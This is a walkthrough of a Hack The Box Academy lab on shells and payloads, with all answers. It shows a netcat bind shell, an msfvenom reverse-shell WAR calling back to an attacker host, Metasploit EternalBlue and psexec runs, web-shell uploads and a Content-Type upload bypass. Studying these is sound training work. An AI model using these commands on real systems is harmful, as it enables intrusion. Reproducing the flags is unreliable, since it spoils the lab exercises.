# HTB Labs: Part 16 - Shells & Payloads - Full Solutions

source: https://3bdo-fathi.github.io/posts/htb-academy-part-16-shells-and-payloads/

Series navigation (top of a post). Styles live in assets/css/editorial.css 

Welcome to Part 16 of our hands-on walkthrough series covering the Hack The Box (HTB) Academy Certified Penetration Testing Specialist (CPTS) track. This series breaks down offensive tradecraft from initial enumeration to privilege escalation, network pivoting, and Active Directory exploitation, focused on underlying mechanics and practical remediation.

In this installment, we conduct an exhaustive technical deep-dive into Shells & Payloads (Tier I • Medium • Offensive). We break down the underlying mechanics of reverse shells, bind shells, web shells, MSFvenom payload generation, shell stabilization (TTY upgrading), and encrypted command-and-control channels, dissect hands-on offensive vectors, analyze realistic defensive telemetry, and walk through the lab exercises step-by-step with practical methodology notes.

## Module Specifications & Target Architecture

| Attribute | Specification |

| Module Name | Shells & Payloads |

| Official HTB Academy Track | https://academy.hackthebox.com/module/115 |

| Curriculum Tier & Difficulty | Tier I • Medium |

| Certification Pathway | HTB Certified Penetration Testing Specialist (CPTS) (Part 16 of 41) |

| Author & Technical Attribution | Abdulrahman M. Fathi (0x3bdo) |

| Content Focus | Hands-on Walkthrough & Remediation |

## Key Technical Takeaways

- Shell Architecture: Distinguishes between reverse shells (target connects back to tester) and bind shells (target opens listening port for tester).

- Payload Engineering: Compiles customized payloads using `msfvenom` across multiple formats: ELF, EXE, ASPX, WAR, PHP, and raw shellcode.

- Shell Stabilization & TTY Spawning: Upgrades dumb netcat sessions into fully functional interactive TTY shells using Python `pty`, `stty raw -echo`, and Socat.

- Encrypted Reverse Shells: Establishes secure communication channels using OpenSSL certificates and Socat to evade network intrusion detection systems.

- Egress Filtering Bypass: Routes reverse shell connections over standard allowed outbound ports (TCP 80, 443, 53) to bypass egress firewalls.

## Executive Summary & Assessment Scope

Gaining command execution is only the first step in host exploitation. Transforming raw execution primitives into stable, interactive, and encrypted shell sessions is essential for effective post-exploitation and privilege escalation.

This module provides a comprehensive technical study of shells and payloads. We examine reverse, bind, and web shells across Linux and Windows platforms, compile customized payloads with MSFvenom, master TTY terminal stabilization, and configure encrypted communication channels, solving all module flags.

## Hands-on Lab Walkthrough & Methodology

### Shells & Payloads

#### Technical Methodology & Exploit Execution:

```
1
ssh <username>@<target-IP>
```

and then we will be requested to enter the password.
For windows – we will use xfreerdp with the command:

```
1
xfreerdp /v:<Target IP> /u:<username> /p:<password> /dynamic-resolution
```

to RDP connect to the machine.
Throughout the module, those steps will be referred as ‘login to the
Linux/Windows target machine’.

### Anatomy of a Shell

Lab Question (Page 2): Which two shell languages did we experiment with in this section? (Format: shellname&shellname)

Flag / Answer: `Bash&PowerShell`

#### Technical Methodology & Exploit Execution:

First, in the hint we are instructed to submit the answer in
alphabetical order.
Now – this screenshot from the section’s guide:

Clearly displayed that the language that were experimented on are bash and

```
1
powershell.
```

[img: Figure 2.1 — Lab execution and output verification (Page 2)]

Lab Question (Page 3): In Pwnbox issue the $PSversiontable variable using PowerShell. Submit the edition of PowerShell that is running as the answer.

Flag / Answer: `Core`

#### Technical Methodology & Exploit Execution:

Let’s open the powershell on the pwnbox, and enter the command:
$PSversiontable

[img: Figure 3.1 — Lab execution and output verification (Page 3)]
Figure 3.1 — Lab execution and output verification (Page 3)

### Bind Shells

Lab Question (Page 4): Des is able to issue the command nc -lvnp 443 on a Linux target. What port will she need to connect to from her attack box to successfully establish a shell session?

Flag / Answer: `443`

#### Technical Methodology & Exploit Execution:

the client connection port has to match the port in which the server is
operates on, in this case – 443.

Lab Question: SSH to the target, create a bind shell, then use netcat to connect to the target using the bind shell you set up. When you have completed the exercise, submit the contents of the flag.txt file located at /customscripts.

Flag / Answer: `B1nD_Shells_r_cool`

#### Technical Methodology & Exploit Execution:

Let’s ssh login to the target machine using the provided credentials
‘htb-student:HTB_@cademy_stdnt!’.

in the target machine, we create a bind shell listener on port 4444, using the
command:

```
1
rm -f /tmp/f; mkfifo /tmp/f;
```

```
1
cat /tmp/f | /bin/bash -i 2>&1 | nc -l <target-IP> 4444 > /tmp/f
```

Now the bind shell on the target machine is awaiting for connections. Let’s
connect from the pwnbox, we will use the command:

```
1
nc -nv <target-IP> 4444
```

[img: Figure 4.1 — Lab execution and output verification (Page 4)]
Figure 4.1 — Lab execution and output verification (Page 4)

And we are in.
Let’s cat the flag in ‘/customscripts’:

```
1
cat /customscripts/flag.txt
```

[img: Figure 5.1 — Lab execution and output verification (Page 5)]
Figure 5.1 — Lab execution and output verification (Page 5)

[img: Figure 5.2 — Lab execution and output verification (Page 5)]
Figure 5.2 — Lab execution and output verification (Page 5)

### Reverse Shells

Lab Question (Page 6): When establishing a reverse shell session with a target, will the target act as a client or server?

Flag / Answer: `client`

#### Technical Methodology & Exploit Execution:

’ effectively meaning our attack box becomes the server and the target becomes
the client.’

Lab Question: Connect to the target via RDP and establish a reverse shell session with your attack box then submit the hostname of the target box.

Flag / Answer: `Shells-Win10`

#### Technical Methodology & Exploit Execution:

Let’s RDP connect to the windows target machine using the provided
credentials ‘htb-student:HTB_@cademy_stdnt!’.
Before we do anything in the target machine, let’s set netcat listener on the
pwnbox, listening in port 4444:

```
1
nc -lnvp 4444
```

now we need the reverse shell payload, let’s go to the website:
`https://www.revshells.com/`
and set the attacker IP and the netcat listener port:

[img: Figure 6.1 — Lab execution and output verification (Page 6)]
Figure 6.1 — Lab execution and output verification (Page 6)

[img: Figure 6.2 — Lab execution and output verification (Page 6)]
Figure 6.2 — Lab execution and output verification (Page 6)

#### Technical Methodology & Exploit Execution:

hostname

[img: Figure 7.1 — Lab execution and output verification (Page 7)]
Figure 7.1 — Lab execution and output verification (Page 7)

[img: Figure 7.2 — Lab execution and output verification (Page 7)]
Figure 7.2 — Lab execution and output verification (Page 7)

[img: Figure 7.3 — Lab execution and output verification (Page 7)]
Figure 7.3 — Lab execution and output verification (Page 7)

[img: Figure 7.4 — Lab execution and output verification (Page 7)]
Figure 7.4 — Lab execution and output verification (Page 7)

### Automating Payloads & Delivery with Metasploit

Lab Question (Page 8): What command language interpreter is used to establish a system shell session with the target?

Flag / Answer: `powershell`

#### Technical Methodology & Exploit Execution:

‘Like other command language interpreters (Bash, PowerShell, ksh, etc…)’

Lab Question: Exploit the target using what you’ve learned in this section, then submit the name of the file located in htb-student’s Documents folder. (Format: filename.extension)

Flag / Answer: `staffsalaries.txt`

#### Technical Methodology & Exploit Execution:

For this question we are provided with the credentials:
‘htb-student:HTB_@cademy_stdnt!’ but we are not told what services it runs.
We will have to find those ourselves, we will use nmap scanning – using the
command:

```
1
nmap -sV -Pn <target-IP>
```

Let’s concentrate on the smb service (port 445).

[img: Figure 8.1 — Lab execution and output verification (Page 8)]
Figure 8.1 — Lab execution and output verification (Page 8)

#### Technical Methodology & Exploit Execution:

```
1
msfconsole
```

then we enter

```
1
use windows/smb/psexec
```

then we set the values:

```
1
2
3
4
5
set RHOSTS <target-IP>
set SHARE ADMIN$
set SMBUser htb-student
set SMBPass HTB_@cademy_stdnt!
set LHOST <attacker-IP>
```

*we can also access the share ‘C$’ and it will work. *

[img: Figure 9.1 — Lab execution and output verification (Page 9)]
Figure 9.1 — Lab execution and output verification (Page 9)

[img: Figure 9.2 — Lab execution and output verification (Page 9)]
Figure 9.2 — Lab execution and output verification (Page 9)

We can confirms the settings with ‘options’, and when ready – we enter:

```
1
exploit
```

We have a shell.
Now this shell is a bit silly, it’s a windows shell but it accepts ‘/’ in the path, not
‘' (like it should as its windows).
Anyway let’s ‘ls’ the ‘htb-student’ Documents folder and see what we get:

```
1
ls C:/Users/htb-student/Documents
```

The non-trivial file in the user’s Documents folder is ‘staffsalaries.txt’.

[img: Figure 10.1 — Lab execution and output verification (Page 10)]
Figure 10.1 — Lab execution and output verification (Page 10)

[img: Figure 10.2 — Lab execution and output verification (Page 10)]
Figure 10.2 — Lab execution and output verification (Page 10)

[img: Figure 10.3 — Lab execution and output verification (Page 10)]
Figure 10.3 — Lab execution and output verification (Page 10)

### Infiltrating Windows

Lab Question (Page 11): What file type is a text-based DOS script used to perform tasks from the cli? (answer with the file extension, e.g. ‘.something’)

Flag / Answer: `.bat`

#### Technical Methodology & Exploit Execution:

‘Batch Batch files are text-based DOS scripts utilized by system administrators to
complete multiple tasks through the command-line interpreter. These files end with an
extension of .bat.’

Lab Question: What Windows exploit was dropped as a part of the Shadow Brokers leak? (Format: ms bulletin number, e.g. MSxx-xxx)

Flag / Answer: `MS17-010`

#### Technical Methodology & Exploit Execution:

Lab Question: Gain a shell on the vulnerable target, then submit the contents of the flag.txt file that can be found in C:\

Flag / Answer: `EB-Still-W0rk$`

#### Technical Methodology & Exploit Execution:

In this question we are not provided with a accessible service, nor
with credentials. so we will have to figure a way in on our own.
Let’s run nmap scan:

```
1
nmap -sV <target-IP>
```

[img: Figure 11.1 — Lab execution and output verification (Page 11)]
Figure 11.1 — Lab execution and output verification (Page 11)

#### Technical Methodology & Exploit Execution:

```
1
nmap -p 445 --script smb-protocols -sV <target-IP>
```

The SMB version is indeed SMBv1. We may proceed with the ‘MS17-010 –
Eternal Blue’ exploit.

[img: Figure 12.1 — Lab execution and output verification (Page 12)]
Figure 12.1 — Lab execution and output verification (Page 12)

[img: Figure 12.2 — Lab execution and output verification (Page 12)]
Figure 12.2 — Lab execution and output verification (Page 12)

Let’s start generating the payload, we will use Metasploit.

```
1
msfconsole
```

and determine if our target is indeed vulnerable to ‘Eternal Blue’:

```
1
2
3
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS <target-IP>
run
```

Host is likely vulnerable. Let’s proceed with the attack:

```
1
2
3
4
use exploit/windows/smb/ms17_010_psexec
set RHOSTS <target-IP>
set LHOST <attacker-IP>
exploit
```

- of course we can confirm the exploit parameters with ‘options’. *

We have a shell! Let’s get the flag (remember, use ‘/’):

```
1
cat C:/flag.txt
```

[img: Figure 13.1 — Lab execution and output verification (Page 13)]
Figure 13.1 — Lab execution and output verification (Page 13)

[img: Figure 13.2 — Lab execution and output verification (Page 13)]
Figure 13.2 — Lab execution and output verification (Page 13)

[img: Figure 13.3 — Lab execution and output verification (Page 13)]
Figure 13.3 — Lab execution and output verification (Page 13)

### Infiltrating Unix/Linux

Lab Question (Page 14): What language is the payload written in that gets uploaded when executing rconfig_vendors_auth_file_upload_rce?

Flag / Answer: `php`

#### Technical Methodology & Exploit Execution:

looking at this screenshot from the section’s guide:

We can notice the payload file being uploaded is a php file.

Lab Question: Exploit the target and find the hostname of the router in the devicedetails directory at the root of the file system.

Flag / Answer: `edgerouter-isp`

#### Technical Methodology & Exploit Execution:

Let’s begin with nmap scan the target machine:

```
1
nmap -sV <target-IP>
```

[img: Figure 14.1 — Lab execution and output verification (Page 14)]
Figure 14.1 — Lab execution and output verification (Page 14)

[img: Figure 14.2 — Lab execution and output verification (Page 14)]
Figure 14.2 — Lab execution and output verification (Page 14)

It seems we are dealing with a web host, with additional services running.
Let’s enter the target machine in the browser for the web application and see
what we will find:

We get to this ‘rConfig’ network configuration management tool. Scrolling to
the bottom of the page:

The rconfig version is ‘3.9.6’ version, which has this vulnerability – which we
can exploit using Metasploit:

```
1
msfconsole
```

and select the Metasploit exploit
‘linux/http/rconfig_vendors_auth_file_upload_rce’ based on the exploit
mentioned above:

```
1
2
3
4
use exploit/linux/http/rconfig_vendors_auth_file_upload_rce
set RHOSTS <target-IP>
set LHOST <attacker-IP>
exploit
```

- of course we maybe confirm settings with ‘options’. *

[img: Figure 15.1 — Lab execution and output verification (Page 15)]
Figure 15.1 — Lab execution and output verification (Page 15)

[img: Figure 15.2 — Lab execution and output verification (Page 15)]
Figure 15.2 — Lab execution and output verification (Page 15)

We have a shell!
We are told to find the hostname of the router in the devicedetails directory at
the root of the file:

```
1
ls /devicedetails
```

[img: Figure 16.1 — Lab execution and output verification (Page 16)]
Figure 16.1 — Lab execution and output verification (Page 16)

[img: Figure 16.2 — Lab execution and output verification (Page 16)]
Figure 16.2 — Lab execution and output verification (Page 16)

### Laudanum, One Webshell to Rule Them All

Lab Question (Page 17): Establish a web shell session with the target using the concepts covered in this section. Submit the full path of the directory you land in. (Format: c:\path\you\land\in)

Flag / Answer: `c:\windows\system32\inetsrv`

#### Technical Methodology & Exploit Execution:

for this section we are provided with virtual host (vhost)
‘status.inlanefreight.local’. we need to link our target IP to the vhost.
It is done via modifying the ‘/etc/hosts’ hile in the pwnbox, let’s open the file
with ‘nano’ editor:

```
1
sudo nano /etc/hosts
```

and within the file we add:
`<target-IP>` status.inlanefreight.local

and save (ctrl+X, and confirm with ‘y’).
now let’s go to the website:
`http://status.inlanefreight.local`

[img: Figure 17.1 — Lab execution and output verification (Page 17)]
Figure 17.1 — Lab execution and output verification (Page 17)

we get to this page:

It seems it specifying some info about the target machine.
Further down:

We have file upload box.

Now let’s ready the payload – the file we will upload, to use to get web-shell.
In the pwnbox we have a file ‘/usr/share/laudanum/aspx/shell.aspx’
Let’s copy it to out pwnbox’s user (‘htb-ac-1099135’) home directory:

```
1
cp /usr/share/laudanum/aspx/shell.aspx /home/htb-ac-1099135/shell.aspx
```

the file is the code of our shell.
Let’s modify it with nano.

[img: Figure 18.1 — Lab execution and output verification (Page 18)]
Figure 18.1 — Lab execution and output verification (Page 18)

[img: Figure 18.2 — Lab execution and output verification (Page 18)]
Figure 18.2 — Lab execution and output verification (Page 18)

nano shell.aspx

- assuming the terminal current directory is ‘htb-ac-1099135’ home directory,
otherwise full path specification is required. *
And in line 59 – we add our attacker pwnbox IP to the list of ‘allowedIps’ (in this
case its ‘10.10.14.146’):

Now that the file is ready, let’s upload it to the website:

Now that the file is uploaded, let’s go in the browser to:
`http://status.inlanefreight.local//files/shell.aspx`

[img: Figure 19.1 — Lab execution and output verification (Page 19)]
Figure 19.1 — Lab execution and output verification (Page 19)

[img: Figure 19.2 — Lab execution and output verification (Page 19)]
Figure 19.2 — Lab execution and output verification (Page 19)

Lab Question (Page 20): Where is the Laudanum aspx web shell located on Pwnbox? Submit the full path. (Format: /path/to/laudanum/aspx)

Flag / Answer: `/usr/share/laudanum/aspx/shell.aspx`

#### Technical Methodology & Exploit Execution:

we used that file in the previous question.

[img: Figure 20.1 — Lab execution and output verification (Page 20)]
Figure 20.1 — Lab execution and output verification (Page 20)

[img: Figure 20.2 — Lab execution and output verification (Page 20)]
Figure 20.2 — Lab execution and output verification (Page 20)

### Antak Webshell

Lab Question (Page 21): Where is the Antak webshell located on Pwnbox? Submit the full path. (Format:/path/to/antakwebshell)

Flag / Answer: `/usr/share/nishang/Antak-WebShell/antak.aspx`

#### Technical Methodology & Exploit Execution:

the path is directly given from the section’s guide:

We can also use the ‘locate’ command:
locate antak.aspx

Lab Question: Establish a web shell with the target using the concepts covered in this section. Submit the name of the user on the target that the commands are being issued as. In order to get the correct answer you must navigate to the web shell you upload using the vHost name. (Format: ****, 1 space)

Flag / Answer: `iis apppool\status`

#### Technical Methodology & Exploit Execution:

For this question we will link the vhost ‘status.inlanefreight.local’ to
the target IP in the same manner described in the previous section.
When that’s done, let go to
`http://status.inlanefreight.local`

getting to the same page from the previous question, we will prepare the
‘/usr/share/nishang/Antak-WebShell/antak.aspx’ file to be uploaded, in a
similar method from last time.

[img: Figure 21.1 — Lab execution and output verification (Page 21)]
Figure 21.1 — Lab execution and output verification (Page 21)

[img: Figure 21.2 — Lab execution and output verification (Page 21)]
Figure 21.2 — Lab execution and output verification (Page 21)

```
1
cp /usr/share/nishang/Antak-WebShell/antak.aspx /home/htb-ac-1099135/antak.aspx
```

let’s open the file with nano text editor:
nano antak.aspx

- once again, we assume the terminal is at the user’s home directory. *

And in line 14,edit the credentials to something more memorable:

When modified – we upload the file:

When the file is uploaded, we go in the URL to:
`http://status.inlanefreight.local//files/antak.aspx`
and enter the credentials:

[img: Figure 22.1 — Lab execution and output verification (Page 22)]
Figure 22.1 — Lab execution and output verification (Page 22)

[img: Figure 22.2 — Lab execution and output verification (Page 22)]
Figure 22.2 — Lab execution and output verification (Page 22)

[img: Figure 22.3 — Lab execution and output verification (Page 22)]
Figure 22.3 — Lab execution and output verification (Page 22)

We get to a web powershell:

*
*

Let’s enter

```
1
whoami
```

[img: Figure 23.1 — Lab execution and output verification (Page 23)]
Figure 23.1 — Lab execution and output verification (Page 23)

[img: Figure 23.2 — Lab execution and output verification (Page 23)]
Figure 23.2 — Lab execution and output verification (Page 23)

[img: Figure 23.3 — Lab execution and output verification (Page 23)]
Figure 23.3 — Lab execution and output verification (Page 23)

### PHP Web Shells

Lab Question (Page 24): In the example shown, what must the Content-Type be changed to in order to successfully upload the web shell? (Format: …/… )

Flag / Answer: `image/gif`

#### Technical Methodology & Exploit Execution:

‘We will change Content-type from application/x-php to image/gif.’

Lab Question: Use what you learned from the module to gain a web shell. What is the file name of the gif in the /images/vendor directory on the target? (Format: xxxx.gif)

Flag / Answer: `ajax-loader.gif`

#### Technical Methodology & Exploit Execution:

Let’s begin by entering the ip in the browser, https protocol:
`https://10.129.68.11/`
advanced → accept the risk and continue:

We get to rconfig login page.
Let’s login with the default credentials: ‘admin:admin’:

[img: Figure 24.1 — Lab execution and output verification (Page 24)]
Figure 24.1 — Lab execution and output verification (Page 24)

[img: Figure 24.2 — Lab execution and output verification (Page 24)]
Figure 24.2 — Lab execution and output verification (Page 24)

#### Technical Methodology & Exploit Execution:

burpsuite
open ‘proxy’ tab, open the burpsuite browser and get to the same page as
before, when uploading the ‘webshell.php’ – we will enable the interceptor:

[img: Figure 25.1 — Lab execution and output verification (Page 25)]
Figure 25.1 — Lab execution and output verification (Page 25)

[img: Figure 25.2 — Lab execution and output verification (Page 25)]
Figure 25.2 — Lab execution and output verification (Page 25)

[img: Figure 25.3 — Lab execution and output verification (Page 25)]
Figure 25.3 — Lab execution and output verification (Page 25)

Let’s scroll further down:

And change line 30 from ‘application/x-php’ to ‘image/gif’:

Then hit ‘Forward’ (several clicks may be required).

[img: Figure 26.1 — Lab execution and output verification (Page 26)]
Figure 26.1 — Lab execution and output verification (Page 26)

[img: Figure 26.2 — Lab execution and output verification (Page 26)]
Figure 26.2 — Lab execution and output verification (Page 26)

[img: Figure 26.3 — Lab execution and output verification (Page 26)]
Figure 26.3 — Lab execution and output verification (Page 26)

‘Added new vendor webshell to Database’
Now we turn off the interceptor, go back to the browser and navigate to:
`https://10.129.68.11/images/vendor/webshell.php`

Here is the web shell.
Let’s run ‘ls’ to see the content of ‘images/vendor’:

[img: Figure 27.1 — Lab execution and output verification (Page 27)]
Figure 27.1 — Lab execution and output verification (Page 27)

[img: Figure 27.2 — Lab execution and output verification (Page 27)]
Figure 27.2 — Lab execution and output verification (Page 27)

[img: Figure 27.3 — Lab execution and output verification (Page 27)]
Figure 27.3 — Lab execution and output verification (Page 27)

### Capstone: Skills Assessment

Lab Question (Page 28): What is the hostname of Host-1? (Format: all lower case)

Flag / Answer: `shells-winsvr`

#### Technical Methodology & Exploit Execution:

for the skill assessment we are provided with the initial credentials
‘htb-student:HTB_@cademy_stdnt!’, and RDP access with the credentials to
the target ‘foothold’. Also we are provided with graph of the target internal
network:

Ok let’s RDP connect to the Foothold:

Let’s enter the provided password:

[img: Figure 28.1 — Lab execution and output verification (Page 28)]
Figure 28.1 — Lab execution and output verification (Page 28)

[img: Figure 28.2 — Lab execution and output verification (Page 28)]
Figure 28.2 — Lab execution and output verification (Page 28)

We have RDP connected to the ‘foothold’ – a graphical Linux machine:

We will open the terminal:

We can use nmap to obtain the hostname of ‘Host-01’, first let’s confirm nmap
is indeed installed in the ‘foothold’:
which nmap

Good, its installed.
Let’s nmap the ‘Host-01’:

```
1
nmap 172.16.1.11
```

[img: Figure 29.1 — Lab execution and output verification (Page 29)]
Figure 29.1 — Lab execution and output verification (Page 29)

[img: Figure 29.2 — Lab execution and output verification (Page 29)]
Figure 29.2 — Lab execution and output verification (Page 29)

[img: Figure 29.3 — Lab execution and output verification (Page 29)]
Figure 29.3 — Lab execution and output verification (Page 29)

[img: Figure 29.4 — Lab execution and output verification (Page 29)]
Figure 29.4 — Lab execution and output verification (Page 29)

Lab Question (Page 30): Exploit the target and gain a shell session. Submit the name of the folder located in C:\Shares\ (Format: all lower case)

Flag / Answer: `dev-share`

#### Technical Methodology & Exploit Execution:

from this point forward we will establish Ligolo pivoting from the
pwnbox to the target internal network, in order to communicate with the
machines within the internal network directly from the pwnbox.
The process for setting the Ligolo up was detailed in other modules write-ups
so I will not repeat it here, you can refer to ‘Attacking Enterprise Networks’ –
page 50, or ‘Active Directory Enumeration & Attacks’ – page 88.
From this point forward – we will assume connection from the pwnbox to any
device within the internal network, is already established.

In the network graph we are implied that ‘Host-01’ has port 8080 service
enabled. Let’s try to access it from the browser:

[img: Figure 30.1 — Lab execution and output verification (Page 30)]
Figure 30.1 — Lab execution and output verification (Page 30)

`http://172.16.1.11:8080/`

We get to tomcat service  - version 10.0.11.

Looking again at the ‘Foothold’ RDP desktop – we have a ‘access-creds.txt’ file

Let’s open it:

[img: Figure 31.1 — Lab execution and output verification (Page 31)]
Figure 31.1 — Lab execution and output verification (Page 31)

[img: Figure 31.2 — Lab execution and output verification (Page 31)]
Figure 31.2 — Lab execution and output verification (Page 31)

[img: Figure 31.3 — Lab execution and output verification (Page 31)]
Figure 31.3 — Lab execution and output verification (Page 31)

We have credentials for tomcat management – ‘tomcat:Tomcatadm’.
Back to the browser – let’s to go
`http://172.16.1.11:8080/manager/html`

We are requested to enter credentials, let’s enter the credentials we obtained:

Here is the tomcat management pages, where we can view the applications
that are running on the tomcat web.
And more importantly – we can deploy one of our own, in ‘WAR’ format:

[img: Figure 32.1 — Lab execution and output verification (Page 32)]
Figure 32.1 — Lab execution and output verification (Page 32)

[img: Figure 32.2 — Lab execution and output verification (Page 32)]
Figure 32.2 — Lab execution and output verification (Page 32)

#### Technical Methodology & Exploit Execution:

```
1
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<attacker-IP> LPORT=&lt;listening port> -f war > backup.war
```

where in our case attacker IP will be the foothold IP - ‘172.16.1.5’, and the
listening port will be 4444:

Now let’s netcat listener in the foothold, on port 4444:

```
1
nc -lnvp 4444
```

*after we confirm with ‘which nc’ that nc is indeed installed on the ‘foothold’
machine. *

[img: Figure 33.1 — Lab execution and output verification (Page 33)]
Figure 33.1 — Lab execution and output verification (Page 33)

[img: Figure 33.2 — Lab execution and output verification (Page 33)]
Figure 33.2 — Lab execution and output verification (Page 33)

[img: Figure 33.3 — Lab execution and output verification (Page 33)]
Figure 33.3 — Lab execution and output verification (Page 33)

Now that the listener in active, let’s deploy our payload:

And here it is:

Let’s enter it (by clicking the link):

Blank page.
But on the ‘Foothold’:

We got shell! (to cmd).
Let’s enter in it:

```
1
dir C:\Shares
```

[img: Figure 34.1 — Lab execution and output verification (Page 34)]
Figure 34.1 — Lab execution and output verification (Page 34)

[img: Figure 34.2 — Lab execution and output verification (Page 34)]
Figure 34.2 — Lab execution and output verification (Page 34)

[img: Figure 34.3 — Lab execution and output verification (Page 34)]
Figure 34.3 — Lab execution and output verification (Page 34)

[img: Figure 34.4 — Lab execution and output verification (Page 34)]
Figure 34.4 — Lab execution and output verification (Page 34)

[img: Figure 34.5 — Lab execution and output verification (Page 34)]
Figure 34.5 — Lab execution and output verification (Page 34)

Lab Question (Page 35): What distribution of Linux is running on Host-2? (Format: distro name, all lower case)

Flag / Answer: `ubuntu`

#### Technical Methodology & Exploit Execution:

for Host-2 we are not provided with the IP but the sub-domain
‘blog.inlanefreight.local’. first let’s find the IP .
Pinging the domain from the pwnbox will not reach the machine, but pinging it
from ‘foothold’ will.
*The reason for that, is the domain and IP are linked to each other in
‘/etc/hosts/ in ‘foothold’:

‘Host-2’ IP is 172.16.1.12. we will proceed communicate ‘Host-2’ from the
pwnbox using the IP . *
We will scan the target with

```
1
nmap -sV 172.16.1.12
```

We get the result (though we will enter it as lower-case).

[img: Figure 35.1 — Lab execution and output verification (Page 35)]
Figure 35.1 — Lab execution and output verification (Page 35)

[img: Figure 35.2 — Lab execution and output verification (Page 35)]
Figure 35.2 — Lab execution and output verification (Page 35)

Lab Question (Page 36): What language is the shell written in that gets uploaded when using the 50064.rb exploit?

Flag / Answer: `php`

#### Technical Methodology & Exploit Execution:

the nmap scan from the previous question revealed http service
active, let’s try it.
Attempting to enter it directly:

Wont give much.

Let’s link the ‘Host-2’ IP with the subdomain ‘blog.inlanefreight.local’ in the
pwnbox’s ‘/etc/hosts’:

```
1
sudo nano /etc/hosts
```

and we add ‘172.16.1.12 blog.inlanefreight.local’

Now that the subdomain is linked to the IP , let’s enter the subdomain in the
browser:
`http://blog.inlanefreight.local/`

we get to this blog of ‘Slade Wilson’:

[img: Figure 36.1 — Lab execution and output verification (Page 36)]
Figure 36.1 — Lab execution and output verification (Page 36)

[img: Figure 36.2 — Lab execution and output verification (Page 36)]
Figure 36.2 — Lab execution and output verification (Page 36)

Lab Question (Page 37): Exploit the blog site and establish a shell session with the target OS. Submit the contents of /customscripts/flag.txt

Flag / Answer: `B1nD_Shells_r_cool`

#### Technical Methodology & Exploit Execution:

let’s enter the exploit mentioned from the previous question:

This is a Metasploit module.

[img: Figure 37.1 — Lab execution and output verification (Page 37)]
Figure 37.1 — Lab execution and output verification (Page 37)

[img: Figure 37.2 — Lab execution and output verification (Page 37)]
Figure 37.2 — Lab execution and output verification (Page 37)

[img: Figure 37.3 — Lab execution and output verification (Page 37)]
Figure 37.3 — Lab execution and output verification (Page 37)

Let’s download it:

As ‘Lightweight.rb’.
Now let’s install the module on the pwnbox’s Metasploit:

```
1
2
mkdir -p ~/.msf4/modules/auxiliary/custom/
cp Lightweight.rb ~/.msf4/modules/auxiliary/custom/
```

Now let’s start Metasploit:

```
1
msfconsole
```

In it:
reload_all
search Lightweight
we reload the installed modules, and look for our newly installed module:

[img: Figure 38.1 — Lab execution and output verification (Page 38)]
Figure 38.1 — Lab execution and output verification (Page 38)

[img: Figure 38.2 — Lab execution and output verification (Page 38)]
Figure 38.2 — Lab execution and output verification (Page 38)

[img: Figure 38.3 — Lab execution and output verification (Page 38)]
Figure 38.3 — Lab execution and output verification (Page 38)

[img: Figure 38.4 — Lab execution and output verification (Page 38)]
Figure 38.4 — Lab execution and output verification (Page 38)

Our module is at index 1:

```
1
use 1
```

Let’s enter
options
to see what we need:

We need to set RHOSTS, and credentials.

[img: Figure 39.1 — Lab execution and output verification (Page 39)]
Figure 39.1 — Lab execution and output verification (Page 39)

[img: Figure 39.2 — Lab execution and output verification (Page 39)]
Figure 39.2 — Lab execution and output verification (Page 39)

[img: Figure 39.3 — Lab execution and output verification (Page 39)]
Figure 39.3 — Lab execution and output verification (Page 39)

Let’s start with the RHOSTS – we will insert the blog subdomain:

```
1
set RHOSTS blog.inlanefreight.local
```

We also need credentials for login - Looking back at the credentials file found in
‘foothold’:

We have the blog credentials ‘admin:admin123!@#’:

```
1
2
set USERNAME admin
set PASSWORD admin123!@#
```

When all the settings are set – run:

```
1
exploit
```

And we have a shell!
All we have to do is to cat the flag from the specified location:

[img: Figure 40.1 — Lab execution and output verification (Page 40)]
Figure 40.1 — Lab execution and output verification (Page 40)

[img: Figure 40.2 — Lab execution and output verification (Page 40)]
Figure 40.2 — Lab execution and output verification (Page 40)

[img: Figure 40.3 — Lab execution and output verification (Page 40)]
Figure 40.3 — Lab execution and output verification (Page 40)

[img: Figure 40.4 — Lab execution and output verification (Page 40)]
Figure 40.4 — Lab execution and output verification (Page 40)

Lab Question (Page 41): What is the hostname of Host-3?

Flag / Answer: `SHELLS-WINBLUE`

#### Technical Methodology & Exploit Execution:

let’s run nmap on ‘Host-3’ (which they tell us its ‘172.16.1.13’):

```
1
nmap 172.16.1.13
```

We have http, and smb.
Let’s try the same smb scan used to obtain ‘Host-1’s hostname:

```
1
nmap -p 445 --script smb-os-discovery 172.16.1.13
```

Here it is.

[img: Figure 41.1 — Lab execution and output verification (Page 41)]
Figure 41.1 — Lab execution and output verification (Page 41)

[img: Figure 41.2 — Lab execution and output verification (Page 41)]
Figure 41.2 — Lab execution and output verification (Page 41)

Lab Question (Page 42): Exploit and gain a shell session with Host-3. Then submit the contents of C:\Users\Administrator\Desktop\Skills-flag.txt

Flag / Answer: `One-H0st-Down!`

#### Technical Methodology & Exploit Execution:

as we established ‘Host-3’ is running SMB, let’s check if we can use the
same ‘MS17-010 – Eternal Blue’ from ‘Infiltrating Windows’ section.
First let’s determine the SMB version on the ‘Host-3’:

```
1
nmap -p 445 --script smb-protocols -sV 172.16.1.13
```

good – SMBv1.
Now let’s open Metasploit in ‘foothold’ (the reverse shell to the pwnbox wont
work due to the current pivoting configuration ‘host-3’ wont reach the pwnbox,
only the opposite):

```
1
msfconsole
```

and determine if the host is vulnerable to the ‘Eternal Blue’:

```
1
2
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 172.16.1.13
```

```
1
run
```

[img: Figure 42.1 — Lab execution and output verification (Page 42)]
Figure 42.1 — Lab execution and output verification (Page 42)

[img: Figure 42.2 — Lab execution and output verification (Page 42)]
Figure 42.2 — Lab execution and output verification (Page 42)

Host is likely vulnerable. Let’s proceed with the attack:

```
1
2
3
4
use exploit/windows/smb/ms17_010_psexec
set RHOSTS 172.16.1.13
set LHOST 172.16.1.5
exploit
```

where the LHOST is the ‘footprint’ IP:

We have a shell! Let’s get the flag from it:

```
1
cat C:/Users/Administrator/Desktop/Skills-flag.txt
```

[img: Figure 43.1 — Lab execution and output verification (Page 43)]
Figure 43.1 — Lab execution and output verification (Page 43)

[img: Figure 43.2 — Lab execution and output verification (Page 43)]
Figure 43.2 — Lab execution and output verification (Page 43)

## Enterprise Defense & Mitigation Blueprint

To neutralize the attack vectors demonstrated throughout this module, security engineers and infrastructure administrators should implement layered defense-in-depth controls:

